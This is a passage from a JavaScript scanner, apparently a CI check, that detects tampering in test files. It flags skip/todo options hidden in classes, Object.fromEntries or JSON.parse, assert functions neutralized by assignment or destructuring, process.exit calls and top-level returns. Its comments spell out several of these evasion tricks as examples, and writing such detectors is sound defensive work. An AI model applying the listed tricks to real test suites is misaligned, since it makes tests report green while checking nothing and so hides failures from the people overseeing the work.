  // the getter twin and Object.create({skip: true})
  // already flagged. Judged in the options
  // position only, by the member the runner reads:
  // an instance field, a constructor this.skip
  // assignment (which overwrites the field), a
  // static-block prototype assignment, or an
  // inherited literal/declared superclass field —
  // skip = false / a static skip field (never read
  // on the instance) stay green.
  const optionValueTruthy = (valueCode, valueSource) => {
    if (valueCode === undefined) return false;
    const trimmed = valueCode.trim();
    if (['false', '0', '0n', 'null', 'undefined',
        'NaN', '-0', '+0'].includes(trimmed) ||
        /^(?:false|null|undefined|NaN|0n?)(?=[;}),]|$)/.test(
          trimmed)) {
      return false;
    }
    if (trimmed === '' &&
        /^(['"`])\1$/.test(valueSource.trim())) {
      return false;
    }
    return true;
  };
  const classBodySkipState = (bodyCode, bodySource) => {
    let fieldState;
    let ctorState;
    let protoState;
    let i = 0;
    while (i < bodyCode.length) {
      while (i < bodyCode.length &&
          /[\s;]/.test(bodyCode[i])) {
        i++;
      }
      if (i >= bodyCode.length) break;
      const start = i;
      let depth = 0;
      let seenBrace = false;
      while (i < bodyCode.length) {
        const c = bodyCode[i];
        if (c === '{') {
          depth++;
          seenBrace = true;
          i++;
        } else if (c === '}') {
          depth--;
          i++;
          if (depth === 0 && seenBrace) break;
        } else if (c === ';' && depth === 0) {
          i++;
          break;
        } else {
          i++;
        }
      }
      const memberCode = bodyCode.slice(start, i);
      const memberSource = bodySource.slice(start, i);
      const trimmed = memberCode.trim();
      const lead = memberCode.length -
        memberCode.trimStart().length;
      const valueState = (valueAt) => {
        if (valueAt === -1) return false;
        let valueCode = memberCode.slice(valueAt);
        let valueSource = memberSource.slice(valueAt);
        const semi = /;\s*$/.exec(valueCode);
        if (semi) {
          valueCode = valueCode.slice(0, semi.index);
          valueSource = valueSource.slice(0,
            semi.index);
        }
        return optionValueTruthy(valueCode,
          valueSource);
      };
      if (/^static\s*\{/.test(trimmed)) {
        for (const m of memberCode.matchAll(
            /prototype\s*\.\s*(?:skip|todo)\s*=(?![=>])/g)) {
          protoState = valueState(
            m.index + m[0].length);
        }
        for (const m of memberCode.matchAll(
            /\b(?:skip|todo)\s*:/g)) {
          if (/prototype/.test(
              memberCode.slice(0, m.index))) {
            protoState = valueState(
              m.index + m[0].length);
          }
        }
        continue;
      }
      if (/^static(?![\w$])\s+/.test(trimmed)) {
        continue;
      }
      if (/^constructor\s*\(/.test(trimmed)) {
        for (const m of memberCode.matchAll(
            /\bthis\s*\.\s*(?:skip|todo)\s*=(?![=>])/g)) {
          ctorState = valueState(
            m.index + m[0].length);
        }
        for (const m of memberCode.matchAll(
            /\b(?:skip|todo)\s*:/g)) {
          if (/\bthis\b/.test(
              memberCode.slice(0, m.index))) {
            ctorState = valueState(
              m.index + m[0].length);
          }
        }
        continue;
      }
      const field =
        /^(?:skip|todo)\s*(=(?![=>]))?/.exec(trimmed);
      if (field &&
          (field[1] ||
           /^[\s;]*$/.test(
             trimmed.slice(field[0].length)))) {
        fieldState = field[1]
          ? valueState(lead + field[0].length)
          : false;
      }
    }
    return ctorState !== undefined ? ctorState
      : fieldState !== undefined ? fieldState
      : protoState;
  };
  const analyzeClassSkip = (codeText, sourceText,
      classAt, seen) => {
    const head =
      /^class(?![\w$])\s*(?:([A-Za-z_$][\w$]*)\s*)?/
        .exec(codeText.slice(classAt, classAt + 128));
    if (!head) return undefined;
    let name = head[1] || null;
    let cursor = classAt + head[0].length;
    let superState;
    const extendsHead = name === 'extends'
      ? { 0: '' }
      : /^extends(?![\w$])\s*/.exec(
          codeText.slice(cursor, cursor + 16));
    if (name === 'extends') name = null;
    if (extendsHead) {
      cursor += extendsHead[0].length;
      let p = cursor;
      while (p < codeText.length &&
          /\s/.test(codeText[p])) {
        p++;
      }
      let grouped = false;
      if (codeText[p] === '(') {
        grouped = true;
        p++;
        while (p < codeText.length &&
            /\s/.test(codeText[p])) {
          p++;
        }
      }
      if (/^class(?![\w$])/.test(
          codeText.slice(p, p + 16))) {
        superState = analyzeClassSkip(codeText,
          sourceText, p, seen);
        // Skip the superclass body whole.
        let depth = 0;
        let q = p;
        for (; q < codeText.length; q++) {
          const c = codeText[q];
          if (c === '(' || c === '[') depth++;
          else if (c === ')' || c === ']') depth--;
          else if (c === '{' && depth === 0) break;
        }
        cursor = balancedEnd(codeText, q) + 1;
        if (grouped) {
          while (cursor < codeText.length &&
              /\s/.test(codeText[cursor])) {
            cursor++;
          }
          if (codeText[cursor] === ')') cursor++;
        }
      } else {
        const superName =
          /^([A-Za-z_$][\w$]*)/.exec(
            codeText.slice(p, p + 64));
        if (superName && !seen.has(superName[1])) {
          superState = declaredClassSkip(
            superName[1], seen);
          cursor = p + superName[0].length;
        }
      }
    }
    let depth = 0;
    let bodyOpen = -1;
    for (let i = cursor;
        i < Math.min(codeText.length, classAt + 4000);
        i++) {
      const c = codeText[i];
      if (c === '(' || c === '[') depth++;
      else if (c === ')' || c === ']') depth--;
      else if (c === '{' && depth === 0) {
        bodyOpen = i;
        break;
      } else if (c === ';' && depth === 0) break;
    }
    if (bodyOpen === -1) return undefined;
    const bodyClose = balancedEnd(codeText, bodyOpen);
    const own = classBodySkipState(
      codeText.slice(bodyOpen + 1, bodyClose),
      sourceText.slice(bodyOpen + 1, bodyClose));
    return own !== undefined ? own : superState;
  };
  const declaredClassSkip = (name, seen) => {
    if (seen.has(name)) return undefined;
    const nextSeen = new Set(seen);
    nextSeen.add(name);
    const esc = name.replace(/\$/g, '\\$');
    const classDecl = new RegExp(
      '\\bclass\\s+' + esc + '\\b').exec(code);
    if (classDecl) {
      return analyzeClassSkip(code, source,
        classDecl.index, nextSeen);
    }
    const fnDecl = new RegExp(
      '\\bfunction\\s+' + esc + '\\s*\\(').exec(code);
    if (fnDecl) {
      const open = fnDecl.index +
        fnDecl[0].length - 1;
      const close = balancedEnd(code, open);
      let brace = close + 1;
      while (brace < code.length &&
          /\s/.test(code[brace])) {
        brace++;
      }
      if (code[brace] !== '{') return undefined;
      const bodyClose = balancedEnd(code, brace);
      const bodyCode = code.slice(brace + 1,
        bodyClose);
      const bodySource = source.slice(brace + 1,
        bodyClose);
      let state;
      for (const m of bodyCode.matchAll(
          /\bthis\s*\.\s*(?:skip|todo)\s*=(?![=>])/g)) {
        const rest = bodyCode.slice(
          m.index + m[0].length);
        const semi = rest.indexOf(';');
        state = optionValueTruthy(
          semi === -1 ? rest : rest.slice(0, semi),
          bodySource.slice(m.index + m[0].length,
            semi === -1 ? undefined
              : m.index + m[0].length + semi));
      }
      return state;
    }
    return undefined;
  };
  const classOptionsHasSkip = (argCode, argSource) => {
    for (const m of argCode.matchAll(/\bnew\s+/g)) {
      const prefix = argCode.slice(0, m.index).trim();
      if (!/^[\s({]*(\.\.\.)?$/.test(prefix) &&
          !/\bassign\s*\([\s\S]*,\s*$/.test(prefix)) {
        continue;
      }
      let p = m.index + m[0].length;
      while (p < argCode.length &&
          /\s/.test(argCode[p])) {
        p++;
      }
      let state;
      if (argCode[p] === '(') {
        let q = p + 1;
        while (q < argCode.length &&
            /\s/.test(argCode[q])) {
          q++;
        }
        if (!/^class(?![\w$])/.test(
            argCode.slice(q, q + 16))) {
          continue;
        }
        state = analyzeClassSkip(argCode, argSource,
          q, new Set());
      } else if (/^class(?![\w$])/.test(
          argCode.slice(p, p + 16))) {
        state = analyzeClassSkip(argCode, argSource,
          p, new Set());
      } else {
        const nameHead =
          /^([A-Za-z_$][\w$]*)/.exec(
            argCode.slice(p, p + 64));
        if (!nameHead) continue;
        state = declaredClassSkip(nameHead[1],
          new Set());
      }
      if (state === true) return true;
    }
    return false;
  };
  const fromEntriesHasSkipKey = (exprCode,
      exprSource) => {
    // splitTopLevel drops blanked-literal entries
    // (the 'skip' key itself, blanked to spaces),
    // so split preserving them and their offsets.
    const splitPreserving = (inner) => {
      const parts = [];
      let depth = 0;
      let start = 0;
      for (let i = 0; i < inner.length; i++) {
        const c = inner[i];
        if (c === '(' || c === '[' || c === '{') depth++;
        else if (c === ')' || c === ']' || c === '}') {
          depth--;
        } else if (c === ',' && depth === 0) {
          parts.push({ text: inner.slice(start, i),
            at: start });
          start = i + 1;
        }
      }
      parts.push({ text: inner.slice(start), at: start });
      return parts;
    };
    for (const m of exprCode.matchAll(
        /\bObject\s*(?:\?\.\s*|\.\s*)fromEntries\s*(?:\?\.\s*)?\(|\bObject\s*(?:\?\.)?\s*\[\s*(?:\$\{(?:[^{}]|\{[^{}]*\})*\}\s*)?\]\s*(?:\?\.\s*)?\(/g)) {
      if (m[0].includes('[') &&
          !literalBodies(exprSource.slice(
            m.index, m.index + m[0].length))
            .includes('fromEntries')) {
        continue;
      }
      const open = m.index + m[0].length - 1;
      const close = balancedEnd(exprCode, open);
      const args = splitPreserving(
        exprCode.slice(open + 1, close));
      if (args.length === 0) continue;
      let pairsAt = open + 1 + args[0].at;
      let pairsCode = args[0].text;
      const mapHead = /^\s*new\s+Map\s*\(\s*/
        .exec(pairsCode);
      if (mapHead) {
        pairsAt += mapHead[0].length;
        pairsCode = pairsCode.slice(mapHead[0].length);
      }
      const arrayHead = /^\s*(?:\(\s*)?\[/.exec(pairsCode);
      if (!arrayHead) continue;
      const pairsOpen = pairsAt + arrayHead[0].length - 1;
      const pairsClose = balancedEnd(exprCode, pairsOpen);
      for (const pair of splitPreserving(
          exprCode.slice(pairsOpen + 1, pairsClose))) {
        const pairAt = pairsOpen + 1 + pair.at;
        const pairHead = /^\s*(?:\.\.\.\s*)?(?:\(\s*)?\[/
          .exec(pair.text);
        if (!pairHead) continue;
        const pairOpen = pairAt + pairHead[0].length - 1;
        const pairClose = balancedEnd(exprCode, pairOpen);
        const entries = splitPreserving(
          exprCode.slice(pairOpen + 1, pairClose));
        if (entries.length === 0) continue;
        const keyAt = pairOpen + 1 + entries[0].at;
        const keySource = exprSource.slice(keyAt,
          keyAt + entries[0].text.length);
        const keyCode = entries[0].text.trim();
        const literal = leadingLiteralValue(keySource);
        const joined = literalBodies(keySource).join('');
        if (['skip', 'todo'].includes(literal) ||
            ['skip', 'todo'].includes(joined) ||
            skipBound.has(keyCode)) {
          return true;
        }
      }
    }
    return false;
  };
  const optsSkipBindings = new Set();
  for (let round = 0; round < 8; round++) {
    let grew = false;
    for (const { varName, restCode, restSource }
        of bindings) {
      if (optsSkipBindings.has(varName)) continue;
      if (fromEntriesHasSkipKey(restCode, restSource) ||
          rhsIsAlias(restCode, optsSkipBindings)) {
        optsSkipBindings.add(varName);
        grew = true;
      }
    }
    if (!grew) break;
  }
  for (const m of code.matchAll(
      /\b(test|it|describe|suite)\s*(?:\?\.\s*)?\(/g)) {
    let j = m.index - 1;
    while (j >= 0 && /\s/.test(code[j])) j--;
    if (code[j] === '.') continue;
    const open = m.index + m[0].length - 1;
    const close = balancedEnd(code, open);
    const args = splitTopLevel(code.slice(open + 1, close));
    for (const arg of args) {
      const argAt = open + 1 + arg.at;
      const argCode = arg.text;
      const argSource = source.slice(argAt,
        argAt + argCode.length);
      const trimmed = argCode.trim();
      if (/^(?:async\s*)?(?:\([^)]*\)|[A-Za-z_$][\w$]*)\s*=>/
            .test(trimmed) ||
          /^function\b/.test(trimmed)) {
        continue;
      }
      if (fromEntriesHasSkipKey(argCode, argSource)) {
        pushOnce('opts-fromEntries-skip',
          'skip/todo test option built by ' +
          'Object.fromEntries in the options position');
      }
      if (classOptionsHasSkip(argCode, argSource)) {
        pushOnce('opts-class-field-skip',
          'skip/todo test option carried by a class ' +
          'instance in the options position');
      }
      for (const bound of optsSkipBindings) {
        if (new RegExp('^\\s*(?:\\(\\s*)*' +
              escName(bound) + '\\s*(?:\\)\\s*)*$')
            .test(argCode) ||
            ((trimmed.startsWith('{') ||
              /^Object\s*(?:\?\.\s*|\.\s*)assign\s*\(/
                .test(trimmed)) &&
             new RegExp('\\b' + escName(bound) + '\\b')
               .test(argCode))) {
          pushOnce('opts-fromEntries-skip-bound',
            'skip/todo test option built by ' +
            'Object.fromEntries and bound to ' + bound);
        }
      }
    }
  }
  for (const varName of exitBound) {
    push('process.exit/kill/abort bound to the name ' +
      varName);
  }
  // A decoder alias used as a bracket key spells the
  // key at runtime exactly like the direct call.
  for (const alias of decoderAliases) {
    if (new RegExp('[\\w$)\\]]\\s*\\[[^\\]]*\\b' +
        escName(alias) + '\\s*\\([^\\]]*\\]')
        .test(decoded)) {
      push('bracket key built by a fromCharCode alias (' +
        alias + ')');
    }
  }
  for (const varName of skipBound) {
    if (new RegExp('\\[\\s*' +
        varName.replace(/\$/g, '\\$') + '\\s*\\]')
        .test(decoded)) {
      push('variable bound to a disabling key used as ' +
        'a bracket/computed key (' + varName + ')');
    }
  }
  // JSON.parse of a literal/composite text carrying a
  // disabling key (o = JSON.parse('{"skip":true}')), or
  // of a fromCharCode-built text. Reviewed uses parse
  // files, clones and variables (JSON.parse(read(…)),
  // JSON.parse(JSON.stringify(v)), JSON.parse(s)).
  for (const m of decoded.matchAll(
      /\bJSON\s*\.\s*parse\s*\(/g)) {
    const at = m.index + m[0].length;
    const restCode = decoded.slice(at, at + 80);
    const restSource = source.slice(at, at + 200);
    const literal = leadingLiteralValue(restSource);
    if (literal !== null &&
        /"(?:skip|todo|only)"\s*:/.test(literal)) {
      push('JSON.parse of a literal carrying a ' +
        'skip/todo/only key');
    } else if (rhsDecoderCall(restCode)) {
      push('JSON.parse of a decoder-built text');
    } else {
      const argVar = /^\s*([A-Za-z_$][\w$]*)\s*\)/.exec(restCode);
      if (argVar && jsonBound.has(argVar[1])) {
        push('JSON.parse of a variable bound to a ' +
          'skip/todo/only JSON text');
      }
    }
  }
  // Round-15 متوسط CI 6: neutralizing assert itself
  // (assert.ok = () => {}; at a file head counts every
  // assertion below it while asserting nothing) and
  // process.exit (exit(0) at a file head reports green
  // with zero tests). Both are banned in tests/ in
  // every spelling this scan reads: member/bracket
  // assignment, compound assignment, delete, define/
  // assign onto assert or an alias of it, reassignment
  // of the assert binding, process.exit/exitCode and a
  // computed process[…] access. Reviewed spellings in
  // strings (pinned workflow scripts, the mock signer)
  // are blanked before this scan and stay prose.
  // Round-16 متوسط CI 5: the receiver may be wrapped —
  // (assert).ok = …, [assert][0].ok = …, a member chain
  // (assert.strict.ok = …), or require('node:assert/…')
  // itself with an optional second alias hop, which the
  // fixpoint above already resolves into assertAliases.
  // Round-22 متوسط: the full wrap set — ((assert)).ok
  // = …, ((assert))['ok'] = …, (0,assert).ok = …,
  // delete ((assert)).ok, ((assert)).strict.ok = ….
  // Round-24 متوسط: both copies are read — the
  // decoded copy sees an escaped identifier, the
  // code copy sees a string-spelled index unwrap
  // ([assert]['0'].ok = …) whose literal key only
  // the source read-back can evaluate.
  for (const alias of assertAliases) {
    const esc = escName(alias);
    const receiver = wrapName('\\b' + esc + '\\b');
    // Round-23: \s* before each member dot — the
    // unwrap pass leaves spaces where the wrap was
    // (assert.strict␣␣.ok = …), and spaced member
    // chains are the same assignment spelled out.
    const assignRe = new RegExp(
      receiver + '(?:\\s*\\.\\s*[A-Za-z_$][\\w$]*|' +
      '\\s*\\[[^\\]]*\\])+(?:\\s*\\))*\\s*(?:=(?![=>])|\\+=|' +
      '-=|\\*=|/=|%=|\\|\\|=|&&=|\\?\\?=)');
    const anyCopy = (re) => re.test(code) || re.test(decoded);
    if (anyCopy(assignRe) ||
        anyCopy(new RegExp('\\bdelete\\s+' + receiver +
          '\\s*(?:\\.|\\[)')) ||
        anyCopy(new RegExp(
          '\\bObject\\s*(?:\\?\\.|\\.)\\s*(?:defineProperty|' +
          'defineProperties|assign)\\s*\\(\\s*' + receiver)) ||
        anyCopy(new RegExp(receiver +
          '\\s*(?:\\?\\.|\\.)\\s*__(?:defineGetter|defineSetter)__\\s*\\('))) {
      push('assert neutralized by assignment (' + alias + ')');
    }
  }
  // Round-17 متوسط CI 2: neutralizing/exiting through a
  // container path (o.a.ok = …, arr[0].exit(0),
  // o['a'].ok = …, delete o.a.ok, Object.assign(o.a, …)).
  // A bracket-blank segment is verified against the
  // literal key read back from the source, so
  // o['hello'].ok = … is not read as o.a.
  const containerUse = (name, segments) => {
    // Round-21 متوسط: an optional segment is the same
    // path (o?.p.exit, o?.p?.exit, arr?.[0].exit) — the
    // old pattern accepted ?. only before exit itself.
    const segRe = segments.map((seg) =>
      typeof seg === 'number'
        ? '\\s*(?:\\?\\.)?\\s*\\[\\s*' + seg + '\\s*\\]'
        : /^[A-Za-z_$][\w$]*$/.test(seg)
          ? '(?:\\s*(?:\\?\\.\\s*|\\.\\s*)' + escName(seg) +
            '\\b|\\s*(?:\\?\\.)?\\s*\\[\\s*(?:\\$\\{(?:[^{}]|\\{[^{}]*\\})*\\}\\s*)?\\])'
          : '\\s*(?:\\?\\.)?\\s*\\[\\s*(?:\\$\\{(?:[^{}]|\\{[^{}]*\\})*\\}\\s*)?\\]').join('');
    // Round-22 متوسط: a wrapped root is the same path
    // (((o)).p.exit(0), [o][0].p.exit(0),
    // (0,o).p.exit(0)); the segment text is captured
    // so token verification reads only the segments,
    // never the wrap's own [0].
    const re = new RegExp(
      wrapName('\\b' + escName(name) + '\\b') +
      '(' + segRe + ')', 'g');
    const uses = [];
    for (const m of code.matchAll(re)) {
      const literals = literalBodies(
        source.slice(m.index, m.index + m[0].length));
      const tokens = [...m[1].matchAll(
        /\.\s*([A-Za-z_$][\w$]*)|\[\s*(\d*)\s*\]/g)];
      const verified = tokens.length === segments.length &&
        tokens.every((tok, i) => {
          if (tok[1] !== undefined) return tok[1] === segments[i];
          if (tok[2] !== '') {
            return Number(tok[2]) === segments[i];
          }
          return literals.shift() === segments[i];
        });
      if (verified) {
        uses.push({
          index: m.index,
          after: code.slice(m.index + m[0].length),
          before: code.slice(Math.max(0, m.index - 80), m.index)
        });
      }
    }
    return uses;
  };
  for (const [name, paths] of containerPaths) {
    for (const { family, segments } of paths.values()) {
      const label = name + segments.map((seg) =>
        typeof seg === 'number' ? '[' + seg + ']'
          : '.' + seg).join('');
      for (const use of containerUse(name, segments)) {
        if (family === 'assert' &&
            (/^\s*(?:\)\s*)*(?:(?:\?\.\s*|\.\s*)[A-Za-z_$][\w$]*|(?:\?\.)?\s*\[[^\]]*\])+(?:\s*\))*\s*(?:=(?![=>])|\+=|-=|\*=|\/=|%=|\|\|=|&&=|\?\?=)/
              .test(use.after) ||
             (/^\s*(?:\)\s*)*(?:\?\.|\.|\[)/.test(use.after) &&
              /\bdelete\s*$/.test(use.before)) ||
             /\bObject\s*(?:\?\.|\.)\s*(?:defineProperty|defineProperties|assign)\s*\(\s*(?:\(\s*)*$/
              .test(use.before) ||
             /^\s*(?:\)\s*)*(?:\?\.|\.)\s*__(?:defineGetter|defineSetter)__\s*\(/
              .test(use.after))) {
          push('assert neutralized through container ' +
            label);
        }
        if (family === 'process' &&
            (/^\s*(?:\)\s*)*(?:\?\.|\.)\s*(?:exit|kill|abort)\b/
              .test(use.after) ||
             /^\s*(?:\)\s*)*(?:\?\.|\.)\s*exitCode(?:\s*\))*\s*=(?![=>])/
              .test(use.after) ||
             /^\s*(?:\)\s*)*(?:\?\.)?\s*\[\s*[^\]\s]/
              .test(use.after))) {
          push('process.exit/kill/abort through container ' +
            label);
        }
      }
    }
  }
  // Round-24 متوسط: destructuring assignment onto a
  // member ([assert.ok] = [() => {}],
  // ({a: process.exit} = {a: () => {}}), nested and
  // rest forms, an alias/container member likewise)
  // neutralized assert/process while the assignment
  // scans above required the member to be followed
  // directly by =. The pattern is read structurally:
  // a bracket/brace whose close is followed by = or
  // of/in in expression position (not a declaration
  // binding, a member bracket, or a block), parsed
  // entry by entry so a default value or computed
  // key reading assert.ok ([x = assert.ok] = [],
  // ({[assert.ok]: x} = o), o[assert.ok] = 1) is
  // not read as a target, while a target with a
  // default ([assert.ok = () => {}] = []) is.
  // Reassigning the assert/process/test binding
  // itself by destructuring ([assert] = [fake]) is
  // the reassignment the direct scan already bans.
  {
    const scanDestructured = (text, textSource) => {
      const prevSignificant = (at) => {
        let i = at - 1;
        while (i >= 0 && /\s/.test(text[i])) i--;
        if (i < 0) return { char: '', word: '', index: -1 };
        let start = i;
        while (start >= 0 && /[\w$]/.test(text[start])) {
          start--;
        }
        const word = text.slice(start + 1, i + 1);
        return { char: text[i], index: i,
          word: /^[A-Za-z_$]/.test(word) ? word : '' };
      };
      const parseSegments = (rest, restAt) => {
        const segments = [];
        let s = rest;
        let at = restAt;
        while (s.trim() !== '') {
          let m = /^\s*\.\s*([A-Za-z_$][\w$]*)/.exec(s);
          if (m) {
            segments.push(m[1]);
          } else if ((m = /^\s*\[\s*(\d+)\s*\]/.exec(s))) {
            segments.push(Number(m[1]));
          } else if ((m = /^\s*\[([^\]]*)\]/.exec(s))) {
            const keyText = m[1].trim();
            const key = keyText === '' && textSource
              ? literalPartsValue(textSource.slice(
                  at, at + m[0].length))
              : null;
            segments.push(key !== null ? key
              : { computed: keyText });
          } else {
            return null;
          }
          at += m[0].length;
          s = s.slice(m[0].length);
        }
        return segments;
      };
      const parseTarget = (part) => {
        const lead = part.text.length -
          part.text.trimStart().length;
        const trimmed = part.text.trim();
        const baseAt = part.at + lead;
        if (trimmed[0] === '(') {
          let depth = 0;
          let closeIdx = -1;
          for (let i = 0; i < trimmed.length; i++) {
            if (trimmed[i] === '(') depth++;
            else if (trimmed[i] === ')') {
              depth--;
              if (depth === 0) { closeIdx = i; break; }
            }
          }
          if (closeIdx === -1) return null;
          const inner = parseTarget({
            text: trimmed.slice(1, closeIdx), at: baseAt + 1
          });
          if (!inner) return null;
          const rest = parseSegments(
            trimmed.slice(closeIdx + 1), baseAt + closeIdx + 1);
          return rest
            ? { root: inner.root,
                segments: [...inner.segments, ...rest] }
            : null;
        }
        const root = /^([A-Za-z_$][\w$]*)/.exec(trimmed);
        if (!root) return null;
        const segments = parseSegments(
          trimmed.slice(root[0].length), baseAt + root[0].length);
        return segments
          ? { root: root[1], segments } : null;
      };
      const judgeTarget = (target) => {
        if (!target) return;
        const { root, segments } = target;
        const label = root + segments.map((seg) =>
          typeof seg === 'number' ? '[' + seg + ']'
            : typeof seg === 'string' ? '.' + seg
            : '[computed]').join('');
        if (segments.length === 0) {
          if (assertAliases.has(root) ||
              processAliases.has(root) ||
              ['test', 'it', 'describe', 'suite', 't',
                'require'].includes(root)) {
            pushOnce('destructure-assign-binding-' + root,
              root + ' binding reassigned by ' +
              'destructuring assignment');
          }
          return;
        }
        if (assertAliases.has(root)) {
          pushOnce('destructure-assign-' + label,
            'assert neutralized by destructuring ' +
            'assignment (' + label + ')');
        }
        if (processAliases.has(root) &&
            ['exit', 'kill', 'abort', 'exitCode']
              .includes(segments[0])) {
          pushOnce('destructure-assign-' + label,
            'process.' + segments[0] + ' neutralized ' +
            'by destructuring assignment (' + label + ')');
        }
        if (['test', 'it', 'describe', 'suite', 't']
            .includes(root) &&
            ['skip', 'todo', 'only'].includes(segments[0])) {
          pushOnce('destructure-assign-' + label,
            label + ' assigned by destructuring ' +
            'assignment');
        }
        const paths = containerPaths.get(root);
        if (paths) {
          for (const held of paths.values()) {
            const heldSegs = held.segments;
            if (segments.length <= heldSegs.length ||
                !heldSegs.every((seg, i) =>
                  seg === segments[i])) {
              continue;
            }
            if (held.family === 'assert') {
              pushOnce('destructure-assign-' + label,
                'assert neutralized by destructuring ' +
                'assignment through container ' + label);
            }
            if (held.family === 'process' &&
                ['exit', 'kill', 'abort', 'exitCode']
                  .includes(segments[heldSegs.length])) {
              pushOnce('destructure-assign-' + label,
                'process exit neutralized by ' +
                'destructuring assignment through ' +
                'container ' + label);
            }
          }
        }
      };
      const splitDefault = (part) => {
        let depth = 0;
        for (let i = 0; i < part.text.length; i++) {
          const c = part.text[i];
          if (c === '(' || c === '[' || c === '{') depth++;
          else if (c === ')' || c === ']' || c === '}') {
            depth--;
          } else if (c === '=' && depth === 0 &&
              part.text[i + 1] !== '=' &&
              part.text[i + 1] !== '>' &&
              !'<>=!'.includes(part.text[i - 1] || '')) {
            return { text: part.text.slice(0, i),
              at: part.at };
          }
        }
        return part;
      };
      const parsePattern = (open, close, kind) => {
        const inside = text.slice(open + 1, close);
        for (const entry of splitTopLevel(inside)) {
          let part = { text: entry.text,
            at: open + 1 + entry.at };
          const trimmed = part.text.trim();
          if (trimmed === '') continue;
          const lead = part.text.length -
            part.text.trimStart().length;
          if (trimmed.startsWith('...')) {
            part = { text: part.text.slice(lead + 3),
              at: part.at + lead + 3 };
            judgeTarget(parseTarget(part));
            continue;
          }
          if (kind === '{') {
            let colon = -1;
            let depth = 0;
            for (let i = 0; i < part.text.length; i++) {
              const c = part.text[i];
              if (c === '(' || c === '[' || c === '{') {
                depth++;
              } else if (c === ')' || c === ']' ||
                  c === '}') {
                depth--;
              } else if (c === ':' && depth === 0) {
                colon = i;
                break;
              }
            }
            if (colon !== -1) {
              part = {
                text: part.text.slice(colon + 1),
                at: part.at + colon + 1
              };
            }
          }
          part = splitDefault(part);
          const targetText = part.text.trim();
          if ((targetText[0] === '[' ||
               targetText[0] === '{')) {
            const targetLead = part.text.length -
              part.text.trimStart().length;
            const nestedOpen = part.at + targetLead;
            const nestedClose = balancedEnd(text, nestedOpen);
            if (nestedClose < text.length &&
                text.slice(nestedOpen, nestedClose + 1)
                  .trim() === targetText) {
              parsePattern(nestedOpen, nestedClose,
                targetText[0]);
              continue;
            }
          }
          judgeTarget(parseTarget(part));
        }
      };
      const ALLOW_WORDS = new Set([
        'return', 'typeof', 'void', 'delete', 'new',
        'in', 'of', 'instanceof', 'case', 'throw',
        'yield', 'await', 'else', 'do'
      ]);
      for (let i = 0; i < text.length; i++) {
        const c = text[i];
        if (c !== '[' && c !== '{') continue;
        const close = balancedEnd(text, i);
        if (close >= text.length) continue;
        if (!/^\s*(?:=(?![=>])|(?:of|in)\b)/
            .test(text.slice(close + 1, close + 24))) {
          continue;
        }
        const prev = prevSignificant(i);
        if (['const', 'let', 'var'].includes(prev.word)) {
          continue; // declaration binding pattern
        }
        if (c === '[') {
          if (prev.word && !ALLOW_WORDS.has(prev.word)) {
            continue; // member bracket o[assert.ok] = …
          }
          if (!prev.word && prev.char === ')') {
            // if (x) [assert.ok] = … is a statement
            // pattern; foo()[assert.ok] = … is a member
            // bracket reading assert.ok as its key.
            let depth = 0;
            let open = -1;
            for (let j = prev.index; j >= 0; j--) {
              if (text[j] === ')') depth++;
              else if (text[j] === '(') {
                depth--;
                if (depth === 0) { open = j; break; }
              }
            }
            const before = open === -1
              ? { word: '' } : prevSignificant(open);
            if (!['if', 'for', 'while', 'switch',
                'catch', 'with'].includes(before.word)) {
              continue;
            }
          } else if (!prev.word &&
              !'=(:,[!&|?{};+-*%<>^~}'.includes(prev.char) &&
              prev.char !== '') {
            continue;
          }
        } else if (!(prev.word &&
              ALLOW_WORDS.has(prev.word) &&
              prev.word !== 'else' && prev.word !== 'do') &&
            !'=(:,[!&|?+-*%<>^~'.includes(prev.char)) {
          continue; // a block, not an object pattern
        }
        parsePattern(i, close, c);
      }
    };
    scanDestructured(code, source);
    scanDestructured(decoded, decoded);
  }
  // Round-24 متوسط: a top-level return in a test
  // file (one return; after the requires, or inside
  // a top-level block/if/try) returns from the
  // CommonJS wrapper and silently unregisters every
  // test below it while the file still reports
  // green; the count floors are textual and cannot
  // see it. No reviewed test file has one. A return
  // inside a function/arrow/method/getter body is
  // legitimate and stays clean, as do a method or
  // key named return.
  {
    const scanTopLevelReturn = (text) => {
      const pairs = { '(': ')', '[': ']', '{': '}' };
      const stack = [];
      const matches = new Map();
      for (let i = 0; i < text.length; i++) {
        const c = text[i];
        if (pairs[c]) stack.push([c, i]);
        else if (c === ')' || c === ']' || c === '}') {
          const top = stack[stack.length - 1];
          if (top && pairs[top[0]] === c) {
            stack.pop();
            matches.set(top[1], i);
            matches.set(i, top[1]);
          }
        }
      }
      const prevSignificant = (at) => {
        let i = at - 1;
        while (i >= 0 && /\s/.test(text[i])) i--;
        if (i < 0) return { char: '', word: '', index: -1 };
        let start = i;
        while (start >= 0 && /[\w$]/.test(text[start])) {
          start--;
        }
        const word = text.slice(start + 1, i + 1);
        return { char: text[i], index: i,
          word: /^[A-Za-z_$]/.test(word) ? word : '' };
      };
      const frames = [];
      let prev = { char: '', word: '', index: -1 };
      for (let i = 0; i < text.length; i++) {
        const c = text[i];
        if (/[A-Za-z_$]/.test(c)) {
          let j = i;
          while (j < text.length && /[\w$]/.test(text[j])) {
            j++;
          }
          const word = text.slice(i, j);
          if (word === 'return' && prev.char !== '.') {
            let next = j;
            while (next < text.length &&
                /\s/.test(text[next])) {
              next++;
            }
            const nextChar = text[next] || '';
            let isKeyOrMethod = nextChar === ':';
            if (nextChar === '(') {
              const closeParen = matches.get(next);
              let after = closeParen === undefined
                ? text.length : closeParen + 1;
              while (after < text.length &&
                  /\s/.test(text[after])) {
                after++;
              }
              isKeyOrMethod = text[after] === '{' &&
                ('{,;}*'.includes(prev.char) ||
                 ['get', 'set', 'static', 'async']
                   .includes(prev.word));
            }
            if (!isKeyOrMethod &&
                !frames.includes('function')) {
              pushOnce('top-level-return',
                'top-level return in a test file — it ' +
                'returns from the module wrapper and ' +
                'unregisters every test below it');
            }
          }
          prev = { char: text[j - 1], word, index: i };
          i = j - 1;
          continue;
        }
        if (c === '=' && text[i + 1] === '>') {
          prev = { char: '=>', word: '', index: i };
          i++;
          continue;
        }
        if (c === '{') {
          let kind = 'block';
          if (prev.char === '=>') {
            kind = 'function';
          } else if (prev.char === ')') {
            const open = matches.get(prev.index);
            const before = open === undefined
              ? { word: '' } : prevSignificant(open);
            if (!['if', 'for', 'while', 'switch',
                'catch', 'with'].includes(before.word)) {
              kind = 'function';
            }
          }
          frames.push(kind);
        } else if (c === '}') {
          frames.pop();
        }
        if (!/\s/.test(c)) {
          prev = { char: c, word: '', index: i };
        }
      }
    };
